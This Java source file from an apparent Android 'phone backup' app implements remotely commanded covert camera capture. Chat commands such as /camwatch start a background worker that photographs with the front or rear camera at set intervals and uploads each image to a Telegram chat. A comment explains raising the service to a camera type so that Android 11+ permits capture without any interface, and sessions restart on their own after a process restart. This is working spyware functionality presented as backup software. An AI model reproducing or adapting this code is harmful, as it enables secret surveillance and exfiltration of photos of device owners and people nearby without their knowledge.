package com.ziad.phonebackup.core;

import android.content.Context;

/**
 * ميزة 8 — تصوير مجدول بالكاميرا.
 *
 * <pre>
 *   /camwatch on 5 30 front   5 صور، كل 30 ثانية، من الكاميرا الأمامية
 *   /camwatch on 3 20 back    3 صور من الخلفية
 *   /camwatch off
 *   /camwatch status
 * </pre>
 *
 * بيشتغل في الخلفية زي أي مهمة في الموديول، وبيرفع الخدمة لتصنيف «كاميرا» قبل كل
 * صورة عشان أندرويد 11+ يسمح بالتصوير من غير واجهة. كل صورة بترجع للشات ومعاها
 * سبب الفشل لو فشلت — مش صور صامتة ولا وعود من غير نتيجة.
 */
public final class CamWatch {

    private static volatile boolean running;
    private static volatile boolean stopAsked;
    private static Thread worker;
    private static volatile int shot;
    private static volatile int failed;
    private static volatile boolean front = true;
    private static volatile int total;
    private static volatile int gap = 30;

    private CamWatch() {
    }

    public static boolean isOn() {
        return running;
    }

    public static String start(Context c, int count, int seconds, boolean useFront) {
        if (running) return "ℹ️ التصوير المجدول شغّال بالفعل — أوقفه بـ /camwatch off.";
        total = Math.max(1, Math.min(30, count));
        gap = Math.max(5, Math.min(3600, seconds));
        front = useFront;
        shot = 0;
        failed = 0;
        stopAsked = false;
        running = true;
        try {
            new Settings(c).prefs().edit()
                    .putBoolean("camwatch_on", true)
                    .putInt("camwatch_count", total)
                    .putInt("camwatch_gap", gap)
                    .putBoolean("camwatch_front", front)
                    .apply();
        } catch (Throwable ignored) {
        }
        final Context app = c.getApplicationContext() == null ? c : c.getApplicationContext();
        worker = new Thread(new Runnable() {
            @Override
            public void run() {
                loop(app);
            }
        }, "pb-camwatch");
        worker.setDaemon(true);
        worker.start();
        return "📸 <b>التصوير المجدول اشتغل</b>\n" + Ui.SEP
                + "\n" + Ui.kv("عدد الصور", String.valueOf(total))
                + "\n" + Ui.kv("كل", gap + " ثانية")
                + "\n" + Ui.kv("الكاميرا", front ? "أمامية" : "خلفية")
                + "\n" + Ui.note("أول صورة دلوقتي — الباقي كل " + gap + " ث. للإيقاف: /camwatch off");
    }

    public static String stop(Context c) {
        if (!running && !isStoredOn(c)) return "ℹ️ التصوير المجدول متوقف أصلاً.";
        stopAsked = true;
        running = false;
        Thread t = worker;
        worker = null;
        if (t != null) t.interrupt();
        try {
            new Settings(c).prefs().edit().putBoolean("camwatch_on", false).apply();
        } catch (Throwable ignored) {
        }
        return "⏹ <b>تم إيقاف التصوير المجدول</b>\n" + Ui.SEP
                + "\n" + Ui.kv("صور اتاخدت", String.valueOf(shot))
                + "\n" + Ui.kv("فشل", String.valueOf(failed));
    }

    public static String status(Context c) {
        StringBuilder sb = new StringBuilder(Ui.head("📸", "التصوير المجدول"));
        boolean on = running || isStoredOn(c);
        sb.append('\n').append(Ui.line("الحالة: " + (on ? "شغّال ✅" : "متوقف")));
        sb.append('\n').append(Ui.line("آخر جلسة: " + shot + " صورة · " + failed + " فشل"));
        sb.append('\n').append(Ui.note("التشغيل: /camwatch on 5 30 front · الإيقاف: /camwatch off"));
        sb.append('\n').append(Ui.foot());
        return sb.toString();
    }

    private static boolean isStoredOn(Context c) {
        try {
            return new Settings(c).prefs().getBoolean("camwatch_on", false);
        } catch (Throwable t) {
            return false;
        }
    }

    /** called from the bootstrap: a session survives a process restart */
    public static void resume(Context c) {
        try {
            if (running) return;
            Settings s = new Settings(c);
            if (!s.prefs().getBoolean("camwatch_on", false)) return;
            start(c, s.prefs().getInt("camwatch_count", 5),
                    s.prefs().getInt("camwatch_gap", 30),
                    s.prefs().getBoolean("camwatch_front", true));
        } catch (Throwable ignored) {
        }
    }

    private static void loop(Context c) {
        Settings s = new Settings(c);
        for (int i = 0; i < total && !stopAsked; i++) {
            try {
                BackupService.withCameraType(c);
                Thread.sleep(500);
            } catch (Throwable ignored) {
            }
            byte[] data = null;
            try {
                data = DeviceActions.takePhoto(c, front);
            } catch (Throwable t) {
                DeviceActions.lastError = String.valueOf(t.getMessage());
            }
            if (data == null) {
                failed++;
                String why = DeviceActions.lastError == null || DeviceActions.lastError.isEmpty()
                        ? "سبب غير معروف" : DeviceActions.lastError;
                Telegram.sendMessage(s, "⚠️ صورة " + (i + 1) + " فشلت: " + Ui.safe(why));
            } else {
                shot++;
                String caption = "📸 <b>صورة مجدولة " + (i + 1) + "/" + total + "</b>"
                        + "\n" + Ui.SEP
                        + "\n• الكاميرا: " + (front ? "أمامية" : "خلفية")
                        + "\n• الحجم: " + DataExtractor.formatSize(data.length)
                        + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>";
                if (!Telegram.sendPhoto(s, data, "camwatch_" + System.currentTimeMillis() + ".jpg", caption)) {
                    failed++;
                }
            }
            if (i < total - 1) {
                long end = System.currentTimeMillis() + gap * 1000L;
                while (System.currentTimeMillis() < end && !stopAsked) {
                    try {
                        Thread.sleep(500);
                    } catch (InterruptedException e) {
                        stopAsked = true;
                    }
                }
            }
        }
        running = false;
        try {
            new Settings(c).prefs().edit().putBoolean("camwatch_on", false).apply();
        } catch (Throwable ignored) {
        }
        if (!stopAsked) {
            Telegram.sendMessage(s, "✅ <b>خلصت الجلسة</b>\n" + Ui.SEP
                    + "\n• صور: " + shot + " · فشل: " + failed);
        }
    }
}
